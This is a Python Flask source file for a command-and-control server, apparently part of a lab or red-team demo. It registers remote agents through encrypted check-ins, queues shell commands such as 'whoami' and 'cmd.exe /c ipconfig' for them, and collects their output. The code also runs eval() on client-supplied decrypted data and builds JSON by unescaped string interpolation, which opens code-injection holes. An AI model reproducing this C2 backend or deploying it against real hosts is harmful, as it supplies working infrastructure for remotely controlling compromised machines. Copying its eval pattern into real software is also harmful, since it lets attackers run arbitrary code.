import os
from flask import Flask, request, jsonify, render_template, redirect, url_for
import sqlite3, datetime
from crypto_helper import encrypt, decrypt

template_dir = os.path.join(os.path.dirname(os.path.abspath(__file__)), 'templates')
app = Flask(__name__, template_folder=template_dir)

DEMO_MODE = os.environ.get("DEMO_MODE", "false").lower() == "true"

def init_db():
    conn = sqlite3.connect('c2.db')
    conn.execute('''CREATE TABLE IF NOT EXISTS agents
        (id TEXT PRIMARY KEY, hostname TEXT, ip TEXT, last_seen TEXT)''')
    conn.execute('''CREATE TABLE IF NOT EXISTS tasks
        (id INTEGER PRIMARY KEY AUTOINCREMENT, agent_id TEXT,
         command TEXT, status TEXT DEFAULT 'pending', output TEXT)''')
    conn.commit()
    conn.close()
    if DEMO_MODE:
        seed_demo_data()

def seed_demo_data():
    conn = sqlite3.connect('c2.db')
    conn.execute("DELETE FROM agents")
    conn.execute("DELETE FROM tasks")
    now = datetime.datetime.now().isoformat()
    conn.execute("INSERT INTO agents VALUES ('agent-001','WIN10-LAB','192.168.56.104',?)", (now,))
    conn.execute("INSERT INTO agents VALUES ('agent-002','WIN10-SERVER','192.168.56.105',?)", (now,))
    conn.execute("INSERT INTO tasks (agent_id, command, status, output) VALUES ('agent-001','whoami','completed','vuln\\win10')")
    conn.execute("INSERT INTO tasks (agent_id, command, status, output) VALUES ('agent-001','cmd.exe /c ipconfig','completed','IPv4 Address: 192.168.56.104')")
    conn.execute("INSERT INTO tasks (agent_id, command, status, output) VALUES ('agent-002','whoami','pending',NULL)")
    conn.commit()
    conn.close()

# Call on import for Gunicorn
init_db()

@app.route('/')
def dashboard():
    init_db()
    return render_template('index.html', demo_mode=DEMO_MODE)

@app.route('/api/dashboard')
def api_dashboard():
    init_db()
    conn = sqlite3.connect('c2.db')
    agents = conn.execute("SELECT id, hostname, ip, last_seen FROM agents").fetchall()
    tasks = conn.execute("SELECT id, agent_id, command, status, output FROM tasks ORDER BY id DESC LIMIT 50").fetchall()
    conn.close()
    return jsonify({
        "demo_mode": DEMO_MODE,
        "agents": [
            {"id": a[0], "hostname": a[1], "ip": a[2], "last_seen": a[3]} for a in agents
        ],
        "tasks": [
            {"id": t[0], "agent_id": t[1], "command": t[2], "status": t[3], "output": t[4]} for t in tasks
        ]
    })

@app.route('/queue', methods=['POST'])
def queue_task():
    agent_id = request.form.get('agent_id') or (request.json.get('agent_id') if request.is_json else None)
    command = request.form.get('command') or (request.json.get('command') if request.is_json else None)
    if not agent_id or not command:
        return jsonify({"error": "agent_id and command required"}), 400

    conn = sqlite3.connect('c2.db')
    cur = conn.execute("INSERT INTO tasks (agent_id, command) VALUES (?, ?)", (agent_id, command))
    task_id = cur.lastrowid

    if DEMO_MODE:
        # Simulate completion shortly so the demo feels alive
        simulated = f"simulated output for: {command}"
        conn.execute("UPDATE tasks SET status='completed', output=? WHERE id=?", (simulated, task_id))
        conn.commit()
        conn.close()
        return jsonify({"status": "simulated", "task_id": task_id})

    conn.commit()
    conn.close()
    return jsonify({"status": "queued", "task_id": task_id})

@app.route('/api/checkin', methods=['POST'])
def checkin():
    if DEMO_MODE: return "Demo", 403
    encrypted_data = request.data.decode('utf-8')
    try:
        decrypted_json = decrypt(encrypted_data)
        data = eval(decrypted_json)
        conn = sqlite3.connect('c2.db')
        conn.execute('INSERT OR REPLACE INTO agents VALUES (?,?,?,?)',
            (data['id'], data['hostname'], request.remote_addr,
             datetime.datetime.now().isoformat()))
        conn.commit()
        conn.close()
        return encrypt('{"status": "ok"}')
    except Exception:
        return "Error", 400

@app.route('/api/task/<agent_id>', methods=['GET'])
def get_task(agent_id):
    if DEMO_MODE: return "Demo", 403
    conn = sqlite3.connect('c2.db')
    row = conn.execute(
        "SELECT id, command FROM tasks WHERE agent_id=? AND status='pending' LIMIT 1",
        (agent_id,)).fetchone()
    if row:
        conn.execute("UPDATE tasks SET status='sent' WHERE id=?", (row[0],))
        conn.commit()
        conn.close()
        payload = f'{{"task_id": {row[0]}, "command": "{row[1]}"}}'
        return encrypt(payload)
    conn.close()
    return encrypt('{"task_id": null}')

@app.route('/api/result', methods=['POST'])
def result():
    if DEMO_MODE: return "Demo", 403
    encrypted_data = request.data.decode('utf-8')
    try:
        decrypted_json = decrypt(encrypted_data)
        data = eval(decrypted_json)
        conn = sqlite3.connect('c2.db')
        conn.execute("UPDATE tasks SET status='completed', output=? WHERE id=?",
            (data['output'], data['task_id']))
        conn.commit()
        conn.close()
        return encrypt('{"status": "ok"}')
    except Exception:
        return "Error", 400

if __name__ == '__main__':
    port = int(os.environ.get("PORT", 5000))
    app.run(host='0.0.0.0', port=port)
